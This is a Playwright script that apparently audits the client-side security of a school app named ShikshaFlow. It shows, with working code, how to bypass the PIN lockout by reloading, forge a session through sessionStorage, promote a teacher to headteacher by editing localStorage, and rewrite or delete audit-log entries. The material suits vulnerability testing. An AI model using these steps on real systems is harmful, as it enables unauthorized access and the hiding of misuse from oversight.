const { chromium, URL, newCtx, login, ls } = require('./pw.cjs');
const text = async (p) => (await p.locator('body').innerText()).replace(/\n+/g, ' | ').slice(0, 300);
(async () => {
  const browser = await chromium.launch();
  const ctx = await newCtx(browser);
  const page = await ctx.newPage();
  await page.goto(URL); await page.waitForTimeout(1000);
  // 1. lockout then reload
  await page.getByRole('button', { name: /Rao Sir/ }).first().click();
  for (let i = 0; i < 5; i++) { for (const d of '1234') await page.getByRole('button', { name: d, exact: true }).click(); await page.waitForTimeout(250); }
  console.log('after 5 wrong:', await text(page));
  await page.reload(); await page.waitForTimeout(800);
  await login(page, 'Rao Sir', '9999');
  console.log('after reload + correct PIN (lock bypassed?):', await page.evaluate(() => sessionStorage.getItem('shikshaflow.session.v1')));
  // also: a fresh tab is a fresh counter -> unlimited online guessing rate
  await page.evaluate(() => sessionStorage.clear()); await page.reload(); await page.waitForTimeout(800);
  // 2. session forgery: teacher-only device, no PIN
  await page.evaluate(() => sessionStorage.setItem('shikshaflow.session.v1', 'u-rao'));
  await page.reload(); await page.waitForTimeout(800);
  console.log('forged session -> screen:', await text(page));
  // 3. privilege escalation by editing users list (teacher grants self all classes / headteacher)
  await page.evaluate(() => { const u = JSON.parse(localStorage.getItem('shikshaflow.users.v1')); u.find((x) => x.id === 'u-ramesh').role = 'headteacher'; localStorage.setItem('shikshaflow.users.v1', JSON.stringify(u)); sessionStorage.setItem('shikshaflow.session.v1', 'u-ramesh'); });
  await page.reload(); await page.waitForTimeout(800);
  console.log('edited role -> screen:', await text(page));
  // 4. audit log tampering: delete events & rewrite actor, app accepts it
  await page.evaluate(() => { const a = JSON.parse(localStorage.getItem('shikshaflow.audit.v1')); a.forEach((e) => { e.actor = 'Lakshmi Ma\'am'; }); localStorage.setItem('shikshaflow.audit.v1', JSON.stringify(a.filter((e) => e.action !== 'lockout'))); });
  await page.reload(); await page.waitForTimeout(800);
  const a = await ls(page, 'shikshaflow.audit.v1');
  console.log('tampered audit accepted, lockout events left:', a.filter((e) => e.action === 'lockout').length, 'actors:', [...new Set(a.map((e) => e.actor))]);
  await browser.close();
})();
